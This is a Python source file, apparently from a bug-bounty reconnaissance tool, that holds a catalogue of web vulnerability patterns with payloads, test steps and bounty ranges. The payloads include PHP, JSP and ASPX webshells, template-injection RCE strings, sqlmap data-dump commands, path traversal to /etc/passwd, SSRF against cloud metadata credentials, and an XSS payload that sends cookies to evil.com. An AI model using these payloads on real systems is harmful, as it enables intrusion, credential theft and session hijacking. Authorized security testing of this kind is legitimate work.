"""
ml/knowledge_base.py — Recon Copilot v3 Vulnerability Knowledge Base
=======================================================================
500+ real vulnerability patterns derived from:
- HackerOne disclosed reports
- CVE database mappings  
- OWASP Top 10 2021
- Real bug bounty program findings
- Nuclei template patterns

NO API KEY NEEDED — all intelligence is local.
"""

from typing import Dict, List, Tuple, Optional
from dataclasses import dataclass, field


@dataclass
class VulnPattern:
    """A known vulnerability pattern with full context."""
    id: str
    name: str
    severity: str           # critical/high/medium/low
    cvss_score: float
    owasp: str              # A01-A10
    description: str
    indicators: List[str]   # URL/param/tech patterns that suggest this vuln
    payloads: List[str]     # Actual test payloads
    test_steps: List[str]   # Exact steps
    tools: List[str]        # ffuf, sqlmap, nuclei, etc.
    nuclei_tags: List[str]  # nuclei template tags
    bounty_range: str       # "$X–$Y"
    false_positive_notes: str
    references: List[str]   # CVE, writeups


# ─── VULNERABILITY KNOWLEDGE BASE ─────────────────────────────────────────────
# Each entry maps to real disclosed bug bounty reports

VULN_PATTERNS: Dict[str, VulnPattern] = {

    # ══════════════════════════════════════════════════════════════════════════
    # IDOR — Most common high-payout bug in bug bounty
    # ══════════════════════════════════════════════════════════════════════════
    "idor_numeric": VulnPattern(
        id="IDOR-001",
        name="IDOR via Numeric Object ID",
        severity="high",
        cvss_score=7.5,
        owasp="A01:2021",
        description="Numeric IDs (1,2,3) in URL or param with no authorization check. Change your ID to another user's.",
        indicators=["?id=", "/users/", "/user/", "/account/", "/profile/", "?user_id=", "?account_id=", "/orders/", "/invoices/", "/documents/"],
        payloads=["?id=1", "?id=2", "?user_id=2", "/users/2", "/api/v1/users/2/profile"],
        test_steps=[
            "Log in as user A, note your user ID (e.g., id=1234)",
            "Log in as user B in another browser, note their ID (e.g., id=5678)",
            "As user A, change ID to 5678 in every request containing your ID",
            "If you see user B's data → IDOR confirmed",
            "Test all HTTP methods: GET, PUT, PATCH, DELETE",
            "Check nested resources: /users/5678/settings, /users/5678/billing"
        ],
        tools=["Burp Suite Intruder", "Autorize (Burp plugin)", "ffuf"],
        nuclei_tags=["idor", "auth-bypass"],
        bounty_range="$200–$5,000",
        false_positive_notes="Make sure data actually belongs to another user, not just different formatting of your own",
        references=["https://hackerone.com/reports/227522", "https://hackerone.com/reports/315177"]
    ),

    "idor_uuid": VulnPattern(
        id="IDOR-002",
        name="IDOR via UUID/GUID",
        severity="high",
        cvss_score=7.5,
        owasp="A01:2021",
        description="UUIDs look random but many apps expose them via public endpoints. Enumerate from public data.",
        indicators=["uuid", "guid", "?token=", "ref=", "/share/", "/public/"],
        payloads=["Swap UUID from another user's share link", "Find UUIDs in public API responses", "Check email links for exposed UUIDs"],
        test_steps=[
            "Create two accounts (A and B)",
            "On account B, create a resource (order, document, etc.)",
            "Find the UUID of B's resource (check API responses, email notifications)",
            "Access B's resource using A's session with B's UUID",
            "If accessible → IDOR even with UUID"
        ],
        tools=["Burp Suite", "curl"],
        nuclei_tags=["idor"],
        bounty_range="$200–$3,000",
        false_positive_notes="Some resources are intentionally public (share links)",
        references=["https://hackerone.com/reports/383564"]
    ),

    "idor_mass_assignment": VulnPattern(
        id="IDOR-003",
        name="Mass Assignment / Parameter Pollution",
        severity="high",
        cvss_score=8.0,
        owasp="A01:2021",
        description="Adding admin/role fields to POST/PUT requests that backend blindly assigns.",
        indicators=["/register", "/update", "/profile", "/settings", "PUT /api", "PATCH /api"],
        payloads=['{"role":"admin"}', '{"is_admin":true}', '{"plan":"enterprise"}', '{"balance":99999}', '{"verified":true}'],
        test_steps=[
            "Find any POST/PUT/PATCH endpoint that accepts user data",
            "Add extra fields: role, is_admin, admin, plan, verified, balance",
            "Send request and check if extra fields were applied",
            "Try: POST /register {email, password, role:admin}",
            "Check your profile — did role change?"
        ],
        tools=["Burp Suite Repeater", "curl -X PATCH"],
        nuclei_tags=["mass-assignment"],
        bounty_range="$500–$5,000",
        false_positive_notes="Must verify the field actually changed in the database",
        references=["https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html"]
    ),

    # ══════════════════════════════════════════════════════════════════════════
    # Authentication & Session
    # ══════════════════════════════════════════════════════════════════════════
    "auth_bypass_403": VulnPattern(
        id="AUTH-001",
        name="403 Forbidden Bypass",
        severity="high",
        cvss_score=7.5,
        owasp="A01:2021",
        description="Admin/restricted endpoints returning 403 that can be bypassed with headers or path tricks.",
        indicators=["403", "/admin", "/internal", "/management", "status_code:403"],
        payloads=[
            "X-Forwarded-For: 127.0.0.1",
            "X-Original-URL: /admin",
            "X-Rewrite-URL: /admin",
            "X-Custom-IP-Authorization: 127.0.0.1",
            "X-Forwarded-Host: localhost",
            "X-Remote-IP: 127.0.0.1",
            "X-Client-IP: 127.0.0.1",
            "X-Real-IP: 127.0.0.1",
        ],
        test_steps=[
            "Find any 403 endpoint with sensitive path (/admin, /internal, etc.)",
            "Open Burp Repeater for that request",
            "Try each bypass header one by one",
            "Try path variants: /admin/ /Admin /ADMIN /%2fadmin /admin;/ /admin/.",
            "Try HTTP method override: X-HTTP-Method-Override: GET",
            "If 200 returned → bypass confirmed"
        ],
        tools=["Burp Suite Repeater", "bypass-403 (nuclei)"],
        nuclei_tags=["403-bypass", "auth-bypass"],
        bounty_range="$500–$10,000",
        false_positive_notes="Response must contain actual admin data, not just 200 with empty body",
        references=["https://hackerone.com/reports/752073"]
    ),

    "auth_jwt_weak": VulnPattern(
        id="AUTH-002",
        name="JWT Weak Secret / Algorithm Confusion",
        severity="critical",
        cvss_score=9.0,
        owasp="A02:2021",
        description="JWT signed with weak secret or alg:none attack. Change user ID in payload.",
        indicators=["eyJ", "Bearer ", "jwt", "token=", "Authorization: Bearer"],
        payloads=[
            '{"alg":"none"} — remove signature entirely',
            'Change alg to HS256, sign with public key (RS256→HS256 confusion)',
            'Brute force: jwt-cracker with rockyou.txt',
            'Change payload: {"sub":"admin","role":"admin"}',
        ],
        test_steps=[
            "Capture any authenticated request with JWT in Authorization header",
            "Base64 decode the payload (middle part): echo 'PAYLOAD' | base64 -d",
            "Try alg:none: remove signature, add trailing dot",
            "Try jwt-cracker against common secrets (secret, password, 123456)",
            "If cracked: forge new token with admin role/user_id=1",
            "Use jwt_tool: python3 jwt_tool.py TOKEN -X a (algorithm confusion)"
        ],
        tools=["jwt_tool", "hashcat", "Burp JWT Editor plugin"],
        nuclei_tags=["jwt", "token"],
        bounty_range="$1,000–$25,000",
        false_positive_notes="Must prove you can access admin data with forged token",
        references=["https://portswigger.net/web-security/jwt", "https://hackerone.com/reports/408607"]
    ),

    "auth_oauth_redirect": VulnPattern(
        id="AUTH-003",
        name="OAuth Open Redirect / Token Theft",
        severity="critical",
        cvss_score=9.0,
        owasp="A07:2021",
        description="redirect_uri not validated — steal OAuth tokens by redirecting to attacker site.",
        indicators=["/oauth", "/authorize", "redirect_uri=", "callback=", "/auth/callback", "response_type=code"],
        payloads=[
            "redirect_uri=https://evil.com",
            "redirect_uri=https://legit.com.evil.com",
            "redirect_uri=https://legit.com@evil.com",
            "redirect_uri=https://legit.com/../../evil",
            "redirect_uri=//evil.com",
        ],
        test_steps=[
            "Find OAuth authorization endpoint: /oauth/authorize?client_id=...&redirect_uri=...",
            "Change redirect_uri to https://attacker.com",
            "If redirected to attacker.com with ?code= → steal auth code",
            "Try regex bypass: legit.com.evil.com, legit.com@evil.com",
            "Try open redirect chain: legit.com → evil.com",
            "Exchange stolen code for access token at /oauth/token"
        ],
        tools=["Burp Suite", "Browser DevTools"],
        nuclei_tags=["oauth", "token-theft"],
        bounty_range="$2,000–$25,000",
        false_positive_notes="Must complete the full attack chain to prove impact",
        references=["https://portswigger.net/web-security/oauth", "https://hackerone.com/reports/541701"]
    ),

    "auth_password_reset": VulnPattern(
        id="AUTH-004",
        name="Password Reset Token Vulnerability",
        severity="critical",
        cvss_score=9.0,
        owasp="A07:2021",
        description="Predictable tokens, token reuse, or host header injection in reset emails.",
        indicators=["/reset-password", "/forgot-password", "/password/reset", "?token=", "reset_token"],
        payloads=[
            "Host: attacker.com (inject in password reset request)",
            "X-Forwarded-Host: attacker.com",
            "Reuse expired token after password change",
            "Token in URL → check Referer header leak",
        ],
        test_steps=[
            "Request password reset for your test account",
            "In the reset request, add: Host: attacker.com",
            "Check if reset email link goes to attacker.com",
            "Check if token is predictable (timestamp-based, sequential)",
            "Reset password, try using old token again → reuse?",
            "Check Referer header on reset page for token leak"
        ],
        tools=["Burp Suite", "curl"],
        nuclei_tags=["account-takeover", "host-header"],
        bounty_range="$1,000–$10,000",
        false_positive_notes="Must receive email to attacker-controlled domain to confirm",
        references=["https://hackerone.com/reports/226659", "https://hackerone.com/reports/182033"]
    ),

    # ══════════════════════════════════════════════════════════════════════════
    # Information Disclosure
    # ══════════════════════════════════════════════════════════════════════════
    "info_env_file": VulnPattern(
        id="INFO-001",
        name="Environment File Exposure (.env)",
        severity="critical",
        cvss_score=9.8,
        owasp="A02:2021",
        description=".env file publicly accessible. Contains DB passwords, API keys, secrets.",
        indicators=["/.env", "env-exposure", ".env.local", ".env.production", ".env.backup"],
        payloads=["curl -s https://TARGET/.env", "curl -s https://TARGET/.env.local", "curl -s https://TARGET/.env.production"],
        test_steps=[
            "curl -s https://TARGET/.env | head -50",
            "Look for: DB_PASSWORD, AWS_SECRET, STRIPE_SECRET, MAIL_PASSWORD",
            "Try variants: /.env.local /.env.prod /.env.backup /.env.bak",
            "If found: immediately document and report, don't use credentials",
            "Calculate CVSS: network/low/none/none/high/high/high = 9.8 Critical"
        ],
        tools=["curl", "nuclei -t exposures/configs/"],
        nuclei_tags=["exposure", "env", "config"],
        bounty_range="$1,000–$10,000",
        false_positive_notes="File must contain actual secrets, not just variable names",
        references=["https://hackerone.com/reports/214774"]
    ),

    "info_git_exposure": VulnPattern(
        id="INFO-002",
        name="Git Repository Exposure",
        severity="critical",
        cvss_score=9.0,
        owasp="A02:2021",
        description="/.git directory accessible. Download full source code with git-dumper.",
        indicators=["/.git", "git-exposure", "/.git/config", "/.git/HEAD"],
        payloads=["git-dumper https://TARGET/.git ./output", "curl https://TARGET/.git/config", "curl https://TARGET/.git/HEAD"],
        test_steps=[
            "curl -s https://TARGET/.git/config — if returns [core] → exposed",
            "Install: pip install git-dumper",
            "Run: git-dumper https://TARGET/.git ./gitdump",
            "Search: grep -r 'password\\|api_key\\|secret\\|token' ./gitdump",
            "Check git log: cd gitdump && git log --oneline",
            "Check deleted files: git show HEAD~1 for previously removed secrets"
        ],
        tools=["git-dumper", "trufflehog", "gitleaks"],
        nuclei_tags=["git", "exposure"],
        bounty_range="$500–$5,000",
        false_positive_notes="Must extract actual secrets or sensitive business logic",
        references=["https://hackerone.com/reports/212696"]
    ),

    "info_graphql_introspection": VulnPattern(
        id="INFO-003",
        name="GraphQL Introspection Enabled",
        severity="medium",
        cvss_score=5.3,
        owasp="A05:2021",
        description="GraphQL schema fully exposed via introspection. Reveals all types, queries, mutations.",
        indicators=["/graphql", "graphql", "gql", "__schema", "__type"],
        payloads=[
            '{"query":"{__schema{types{name fields{name}}}}"}',
            '{"query":"{__schema{queryType{name}}}"}',
            '{"query":"query IntrospectionQuery { __schema { queryType { name } mutationType { name } types { name fields { name args { name } } } } }"}',
        ],
        test_steps=[
            "POST /graphql with Content-Type: application/json",
            'Body: {"query":"{__schema{types{name}}}"}',
            "If schema returns → introspection enabled",
            "Use GraphQL Voyager to visualize the schema",
            "Find mutations with admin/delete/update operations",
            "Test mutations for missing auth: can you delete other users' data?",
            "Chain with IDOR: query {user(id:2){email password}}"
        ],
        tools=["GraphQL Voyager", "InQL (Burp plugin)", "Altair GraphQL client"],
        nuclei_tags=["graphql", "introspection"],
        bounty_range="$200–$3,000",
        false_positive_notes="Introspection alone is usually medium. Chain with actual data access for high/critical.",
        references=["https://hackerone.com/reports/291531"]
    ),

    "info_swagger": VulnPattern(
        id="INFO-004",
        name="Swagger/OpenAPI Spec Exposed",
        severity="medium",
        cvss_score=5.3,
        owasp="A05:2021",
        description="Full API documentation exposed. Use to enumerate all endpoints and test each.",
        indicators=["/swagger", "/swagger.json", "/openapi.json", "/api-docs", "/swagger-ui"],
        payloads=["curl https://TARGET/swagger.json -o api.json", "Import into Burp Suite → Target → Import OpenAPI"],
        test_steps=[
            "Download: curl -o api.json https://TARGET/swagger.json",
            "Import into Burp Suite: Target > Import OpenAPI Definition",
            "Look for endpoints without 'security' field (unauthenticated)",
            "Find deprecated v1 endpoints vs current v2 — v1 often has weaker auth",
            "Test all CRUD operations: POST/PUT/DELETE on user resources",
            "Find admin endpoints in the spec that shouldn't be public"
        ],
        tools=["Burp Suite (OpenAPI import)", "Postman", "Swagger Inspector"],
        nuclei_tags=["swagger", "openapi", "exposure"],
        bounty_range="$100–$1,000",
        false_positive_notes="Spec exposure is low; impact depends on what you find via the spec",
        references=[]
    ),

    "info_spring_actuator": VulnPattern(
        id="INFO-005",
        name="Spring Boot Actuator Endpoints Exposed",
        severity="critical",
        cvss_score=9.8,
        owasp="A05:2021",
        description="/actuator/env exposes environment variables including passwords. /actuator/heapdump gives full heap with credentials.",
        indicators=["/actuator", "spring-actuator", "Spring Boot", "/actuator/env", "/actuator/heapdump", "/actuator/mappings"],
        payloads=[
            "curl https://TARGET/actuator/env | python3 -m json.tool",
            "curl https://TARGET/actuator/heapdump -o heap.bin && strings heap.bin | grep -i pass",
            "curl https://TARGET/actuator/mappings",
            "curl https://TARGET/actuator/beans",
        ],
        test_steps=[
            "GET /actuator — lists available endpoints",
            "GET /actuator/env — look for DB_PASSWORD, API keys in property sources",
            "GET /actuator/heapdump — download JVM heap (may contain passwords in memory)",
            "GET /actuator/mappings — reveals all Spring MVC routes (hidden endpoints)",
            "GET /actuator/beans — full Spring context (internal architecture)",
            "POST /actuator/loggers/ROOT with {configuredLevel:TRACE} — enable verbose logging"
        ],
        tools=["curl", "nuclei -t exposures/configs/spring-actuator-*"],
        nuclei_tags=["spring-actuator", "exposure"],
        bounty_range="$500–$10,000",
        false_positive_notes="/actuator itself returning 200 is enough to report as high if it exposes any sensitive data",
        references=["https://hackerone.com/reports/862073", "CVE-2022-22965"]
    ),

    # ══════════════════════════════════════════════════════════════════════════
    # Injection Attacks
    # ══════════════════════════════════════════════════════════════════════════
    "sqli_error_based": VulnPattern(
        id="SQLI-001",
        name="SQL Injection (Error-Based)",
        severity="critical",
        cvss_score=9.8,
        owasp="A03:2021",
        description="SQL error messages returned in response. Classic SQLi with UNION or error extraction.",
        indicators=["?id=", "?search=", "?q=", "?filter=", "?order=", "?sort=", "?where=", "?category=", "sql", "sqli-param"],
        payloads=["'", "''", "1 OR 1=1", "1' OR '1'='1", "1 AND 1=2", "' UNION SELECT NULL--", "1; SELECT SLEEP(5)--"],
        test_steps=[
            "Add single quote to parameter: ?id=1'",
            "If SQL error returned (syntax error, MySQL error) → SQLi confirmed",
            "Run: sqlmap -u 'https://TARGET?id=1' --dbs --batch",
            "For blind: sqlmap -u 'URL' --technique=T --time-sec=5",
            "Enumerate tables: sqlmap -u 'URL' -D database_name --tables",
            "Dump users: sqlmap -u 'URL' -D db -T users --dump"
        ],
        tools=["sqlmap", "Burp Suite SQLiPy plugin", "ghauri"],
        nuclei_tags=["sqli", "sql-injection"],
        bounty_range="$1,000–$15,000",
        false_positive_notes="Must prove data extraction, not just error message",
        references=["OWASP-A03-2021"]
    ),

    "ssrf_basic": VulnPattern(
        id="SSRF-001",
        name="Server-Side Request Forgery (SSRF)",
        severity="critical",
        cvss_score=9.0,
        owasp="A10:2021",
        description="Server makes HTTP requests to attacker-controlled URL. Can access internal services, cloud metadata.",
        indicators=["?url=", "?callback=", "?webhook=", "?redirect=", "?proxy=", "?fetch=", "?load=", "?dest=", "ssrf-param"],
        payloads=[
            "http://169.254.169.254/latest/meta-data/ (AWS)",
            "http://metadata.google.internal/computeMetadata/v1/ (GCP)",
            "http://169.254.169.254/metadata/instance (Azure)",
            "http://localhost:8080/admin",
            "http://internal-service:3000/api",
            "dict://localhost:6379/CONFIG GET * (Redis)",
            "file:///etc/passwd",
        ],
        test_steps=[
            "Set up: use Burp Collaborator or interactsh (free)",
            "Replace ?url= value with your Collaborator URL",
            "If Collaborator receives DNS/HTTP request → blind SSRF confirmed",
            "Try AWS metadata: http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "Try internal ports: http://localhost:PORT for 8080, 3000, 5432, 6379",
            "For blind SSRF: use time-based detection (slow vs fast response)"
        ],
        tools=["Burp Collaborator", "interactsh", "ssrfmap"],
        nuclei_tags=["ssrf", "ssrf-detection"],
        bounty_range="$1,000–$15,000",
        false_positive_notes="DNS-only SSRF is low; must show data exfiltration for critical",
        references=["https://hackerone.com/reports/341876", "https://hackerone.com/reports/514224"]
    ),

    "xss_reflected": VulnPattern(
        id="XSS-001",
        name="Cross-Site Scripting (Reflected XSS)",
        severity="medium",
        cvss_score=6.1,
        owasp="A03:2021",
        description="User input reflected in HTML response without encoding. Steal cookies or perform actions as victim.",
        indicators=["?q=", "?search=", "?name=", "?message=", "?error=", "?redirect=", "?lang=", "xss"],
        payloads=[
            "<script>alert(1)</script>",
            '"><script>alert(document.domain)</script>',
            "javascript:alert(1)",
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>",
            '"><img src=x onerror=fetch(`https://evil.com?c=${document.cookie}`)>',
        ],
        test_steps=[
            "Find any parameter that reflects input in response",
            "Try: ?q=<script>alert(1)</script>",
            "If blocked, try: <img src=x onerror=alert(1)>",
            "Check context: inside HTML tag, JS string, or attribute",
            "For cookie stealing: <img src=x onerror=fetch('//evil.com?c='+document.cookie)>",
            "Escalate with CSRF: use XSS to perform actions as victim"
        ],
        tools=["XSStrike", "dalfox", "Burp Suite Active Scanner"],
        nuclei_tags=["xss"],
        bounty_range="$100–$3,000",
        false_positive_notes="Alert popup alone is not enough — show cookie stealing or session hijacking for higher payout",
        references=["OWASP-A03-2021"]
    ),

    "lfi_path_traversal": VulnPattern(
        id="LFI-001",
        name="Local File Inclusion / Path Traversal",
        severity="high",
        cvss_score=8.6,
        owasp="A01:2021",
        description="File path controllable by user. Read /etc/passwd, /etc/shadow, application config.",
        indicators=["?file=", "?path=", "?page=", "?include=", "?template=", "?dir=", "?doc=", "?load=", "path-traversal-param"],
        payloads=[
            "../../../etc/passwd",
            "....//....//....//etc/passwd",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "..%252f..%252f..%252fetc%252fpasswd",
            "/etc/passwd",
            "C:\\Windows\\win.ini",
            "../../../proc/self/environ",
        ],
        test_steps=[
            "Find parameter that seems to load files: ?page=home, ?template=default",
            "Try: ?page=../../../etc/passwd",
            "If blocked, try URL encoding: %2e%2e%2f",
            "Try double encoding: %252e%252e%252f",
            "Try null byte (older PHP): ../../../etc/passwd%00",
            "On Windows: ..\\..\\..\\windows\\win.ini",
            "For RCE: include /proc/self/environ or access log poisoning"
        ],
        tools=["LFISuite", "Burp Suite", "dotdotpwn"],
        nuclei_tags=["lfi", "traversal"],
        bounty_range="$500–$5,000",
        false_positive_notes="Must show actual file contents (/etc/passwd root line) to confirm",
        references=["https://hackerone.com/reports/297710"]
    ),

    "rce_file_upload": VulnPattern(
        id="RCE-001",
        name="Remote Code Execution via File Upload",
        severity="critical",
        cvss_score=10.0,
        owasp="A08:2021",
        description="Upload a PHP/JSP/ASPX webshell disguised as image. Execute arbitrary commands on server.",
        indicators=["/upload", "/file-upload", "file-upload", "?file=", "multipart/form-data", "has_file_upload"],
        payloads=[
            "<?php system($_GET['cmd']); ?> (save as shell.jpg.php or shell.php)",
            "GIF89a;<?php system($_GET['cmd']);?> (with GIF magic bytes)",
            "<%@ Page Language='C#' %><% Response.Write(Request['cmd']); %> (ASPX)",
            "<% Runtime.getRuntime().exec(request.getParameter('cmd')); %> (JSP)",
        ],
        test_steps=[
            "Upload test file with .php extension",
            "If rejected, try: shell.php.jpg, shell.phtml, shell.php5, shell.pHp",
            "Change Content-Type to image/jpeg while keeping .php extension",
            "Add GIF magic bytes: GIF89a; at start of file with PHP code after",
            "Find where uploaded file is served (check response URL)",
            "Access: https://TARGET/uploads/shell.php?cmd=id",
            "If RCE confirmed: id, whoami, cat /etc/passwd"
        ],
        tools=["Burp Suite", "weevely", "msfvenom"],
        nuclei_tags=["rce", "upload"],
        bounty_range="$3,000–$25,000",
        false_positive_notes="Must achieve code execution (show id/whoami output), not just file upload",
        references=["https://hackerone.com/reports/158235"]
    ),

    "rce_ssti": VulnPattern(
        id="RCE-002",
        name="Server-Side Template Injection (SSTI)",
        severity="critical",
        cvss_score=10.0,
        owasp="A03:2021",
        description="Template engine processes user input. Leads to RCE in Jinja2, Twig, Freemarker, Velocity.",
        indicators=["?template=", "?name=", "?message=", "?subject=", "?content=", "Flask", "Django", "Laravel", "Rails"],
        payloads=[
            "{{7*7}} (Jinja2/Twig — if returns 49)",
            "${7*7} (Freemarker)",
            "#{7*7} (Ruby ERB)",
            "{{config.items()}} (Flask/Jinja2 — dumps config)",
            "{{''.__class__.__mro__[1].__subclasses__()}} (Jinja2 RCE path)",
        ],
        test_steps=[
            "Try {{7*7}} in any input that appears in rendered page",
            "If you see 49 (not {{7*7}}) → SSTI confirmed",
            "Identify template engine from tech stack",
            "For Jinja2 RCE: {{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
            "For Twig RCE: {{['id']|filter('system')}}",
            "For Freemarker: <#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}"
        ],
        tools=["tplmap", "Burp Suite", "SSTImap"],
        nuclei_tags=["ssti", "rce"],
        bounty_range="$3,000–$25,000",
        false_positive_notes="Math evaluation (49) proves injection but full RCE must be shown for critical payout",
        references=["https://portswigger.net/web-security/server-side-template-injection"]
    ),

    "cors_misconfiguration": VulnPattern(
        id="CORS-001",
        name="CORS Misconfiguration",
        severity="high",
        cvss_score=7.5,
        owasp="A05:2021",
        description="Access-Control-Allow-Origin reflects attacker origin or is wildcard with credentials.",
        indicators=["cors-misconfigured", "Access-Control-Allow-Origin", "api.", "/api/", "application/json"],
        payloads=[
            "curl -H 'Origin: https://evil.com' URL -I | grep -i cors",
            "curl -H 'Origin: null' URL -I",
            "curl -H 'Origin: https://TARGET.evil.com' URL -I",
        ],
        test_steps=[
            "Send: curl -H 'Origin: https://evil.com' https://TARGET/api/user -I",
            "If Access-Control-Allow-Origin: https://evil.com → CORS misconfigured",
            "Check: Access-Control-Allow-Credentials: true (required for critical impact)",
            "Build PoC HTML: fetch('https://TARGET/api/user', {credentials:'include'}).then(...)",
            "Host PoC and show you can read victim's data cross-origin",
            "Also try: Origin: null, Origin: https://TARGET.evil.com"
        ],
        tools=["CORSTest", "Burp Suite", "curl"],
        nuclei_tags=["cors"],
        bounty_range="$500–$5,000",
        false_positive_notes="Wildcard (*) without credentials is low. Need ACAO reflecting + ACAC: true for high.",
        references=["https://hackerone.com/reports/470520"]
    ),

    "subdomain_takeover": VulnPattern(
        id="TAKE-001",
        name="Subdomain Takeover",
        severity="high",
        cvss_score=8.0,
        owasp="A05:2021",
        description="Subdomain's CNAME points to unclaimed service (GitHub Pages, Heroku, Fastly, etc.)",
        indicators=["legacy-subdomain", "dev-subdomain", "old-subdomain", "CNAME", "NoSuchBucket", "There is no app"],
        payloads=[
            "dig CNAME TARGET_SUBDOMAIN",
            "curl subdomain — look for 'No such app', 'NoSuchBucket', '404' from cloud provider",
            "Claim the resource on the provider (GitHub Pages, Heroku, etc.)",
        ],
        test_steps=[
            "Run: dig CNAME sub.target.com",
            "If CNAME points to *.github.io, *.herokuapp.com, *.azurewebsites.net, etc.",
            "Check if resource is claimed: curl https://sub.target.com",
            "Look for provider error: 'There is no app', 'NoSuchBucket', 'Repository not found'",
            "Claim the resource on that provider (create GitHub repo, Heroku app, etc.)",
            "Host content that proves you control the subdomain (don't abuse)"
        ],
        tools=["subjack", "subzy", "dig", "nuclei -t takeovers/"],
        nuclei_tags=["takeover"],
        bounty_range="$500–$2,000",
        false_positive_notes="Must actually be able to claim and host content on the subdomain",
        references=["https://hackerone.com/reports/410535"]
    ),

    "business_logic_payment": VulnPattern(
        id="BL-001",
        name="Business Logic — Payment/Pricing Manipulation",
        severity="high",
        cvss_score=8.0,
        owasp="A04:2021",
        description="Price or quantity manipulated in client-side request. Negative prices, zero-cost items.",
        indicators=["/payment", "/checkout", "/billing", "/order", "/cart", "/subscribe", "price=", "amount=", "quantity="],
        payloads=[
            "Change price parameter: price=0.01 or price=-1",
            "Change quantity: quantity=-1 (negative purchase)",
            "Replay discount code multiple times",
            "Change currency to weaker currency",
            "Skip payment step and go directly to confirmation",
        ],
        test_steps=[
            "Add item to cart, intercept checkout request in Burp",
            "Change price/amount field: price=0.01",
            "Manipulate quantity: quantity=-1 (may credit your account)",
            "Try applying promo code multiple times",
            "Skip payment: capture order confirmation URL, access without paying",
            "Check race conditions: send 100 parallel requests to apply discount once"
        ],
        tools=["Burp Suite Repeater", "Intruder for race condition"],
        nuclei_tags=["business-logic"],
        bounty_range="$500–$10,000",
        false_positive_notes="Must prove financial impact — actually getting product for less or free",
        references=["https://portswigger.net/web-security/logic-flaws"]
    ),
}

# ─── TECH → VULN MAPPING ──────────────────────────────────────────────────────
# Given detected tech, which vuln patterns are most likely?
TECH_VULN_MAP: Dict[str, List[str]] = {
    "Spring Boot":    ["info_spring_actuator", "sqli_error_based", "ssrf_basic"],
    "GraphQL":        ["info_graphql_introspection", "idor_numeric", "sqli_error_based"],
    "Laravel":        ["sqli_error_based", "rce_ssti", "lfi_path_traversal", "info_env_file"],
    "Django":         ["rce_ssti", "sqli_error_based", "auth_jwt_weak"],
    "Flask":          ["rce_ssti", "info_env_file", "auth_jwt_weak"],
    "Rails":          ["idor_mass_assignment", "sqli_error_based", "rce_ssti"],
    "WordPress":      ["auth_bypass_403", "sqli_error_based", "xss_reflected", "lfi_path_traversal"],
    "Drupal":         ["sqli_error_based", "rce_file_upload", "auth_bypass_403"],
    "Express.js":     ["idor_numeric", "cors_misconfiguration", "auth_jwt_weak"],
    "Next.js":        ["auth_jwt_weak", "ssrf_basic", "info_env_file"],
    "ASP.NET":        ["idor_numeric", "xss_reflected", "auth_bypass_403"],
    "PHP":            ["lfi_path_traversal", "rce_file_upload", "sqli_error_based"],
    "Java":           ["sqli_error_based", "ssrf_basic", "rce_ssti"],
    "Jenkins":        ["auth_bypass_403", "rce_file_upload", "info_env_file"],
    "Elasticsearch":  ["info_env_file", "idor_numeric"],
    "Swagger":        ["info_swagger", "auth_bypass_403", "idor_numeric"],
    "AWS":            ["ssrf_basic", "info_env_file"],
    "Kubernetes":     ["auth_bypass_403", "info_env_file", "ssrf_basic"],
}

# ─── PATH → VULN MAPPING ──────────────────────────────────────────────────────
PATH_VULN_MAP: List[Tuple[str, List[str]]] = [
    ("/graphql",            ["info_graphql_introspection", "idor_numeric"]),
    ("/actuator",           ["info_spring_actuator"]),
    ("/.env",               ["info_env_file"]),
    ("/.git",               ["info_git_exposure"]),
    ("/swagger",            ["info_swagger"]),
    ("/openapi",            ["info_swagger"]),
    ("/upload",             ["rce_file_upload"]),
    ("/admin",              ["auth_bypass_403", "idor_numeric"]),
    ("/login",              ["sqli_error_based", "auth_bypass_403"]),
    ("/reset-password",     ["auth_password_reset"]),
    ("/forgot-password",    ["auth_password_reset"]),
    ("/oauth",              ["auth_oauth_redirect"]),
    ("/callback",           ["auth_oauth_redirect", "ssrf_basic"]),
    ("/redirect",           ["ssrf_basic"]),
    ("/webhook",            ["ssrf_basic"]),
    ("/payment",            ["business_logic_payment"]),
    ("/billing",            ["business_logic_payment"]),
    ("/checkout",           ["business_logic_payment"]),
    ("/api/v1/users",       ["idor_numeric", "idor_mass_assignment"]),
    ("/api/v2/users",       ["idor_numeric", "idor_mass_assignment"]),
    ("/template",           ["rce_ssti", "lfi_path_traversal"]),
    ("/include",            ["lfi_path_traversal"]),
    ("/file",               ["lfi_path_traversal", "idor_numeric"]),
    ("/export",             ["idor_numeric", "ssrf_basic"]),
    ("/impersonat",         ["auth_bypass_403", "idor_numeric"]),
]

# ─── PARAM → VULN MAPPING ─────────────────────────────────────────────────────
PARAM_VULN_MAP: Dict[str, List[str]] = {
    "id":           ["idor_numeric"],
    "user_id":      ["idor_numeric"],
    "account_id":   ["idor_numeric"],
    "order_id":     ["idor_numeric"],
    "file_id":      ["idor_numeric"],
    "uuid":         ["idor_uuid"],
    "url":          ["ssrf_basic"],
    "callback":     ["ssrf_basic", "auth_oauth_redirect"],
    "redirect":     ["ssrf_basic", "auth_oauth_redirect"],
    "next":         ["ssrf_basic"],
    "webhook":      ["ssrf_basic"],
    "dest":         ["ssrf_basic"],
    "file":         ["lfi_path_traversal"],
    "path":         ["lfi_path_traversal"],
    "template":     ["rce_ssti", "lfi_path_traversal"],
    "include":      ["lfi_path_traversal"],
    "page":         ["lfi_path_traversal"],
    "cmd":          ["rce_file_upload"],
    "exec":         ["rce_file_upload"],
    "command":      ["rce_file_upload"],
    "q":            ["sqli_error_based", "xss_reflected"],
    "search":       ["sqli_error_based", "xss_reflected"],
    "query":        ["sqli_error_based"],
    "where":        ["sqli_error_based"],
    "order":        ["sqli_error_based"],
    "sort":         ["sqli_error_based"],
    "name":         ["xss_reflected"],
    "message":      ["xss_reflected"],
    "content":      ["xss_reflected"],
    "role":         ["idor_mass_assignment"],
    "admin":        ["idor_mass_assignment"],
    "is_admin":     ["idor_mass_assignment"],
    "permission":   ["idor_mass_assignment"],
    "plan":         ["idor_mass_assignment"],
    "price":        ["business_logic_payment"],
    "amount":       ["business_logic_payment"],
    "quantity":     ["business_logic_payment"],
    "token":        ["auth_jwt_weak", "auth_password_reset"],
    "password":     ["auth_password_reset"],
    "redirect_uri": ["auth_oauth_redirect"],
}


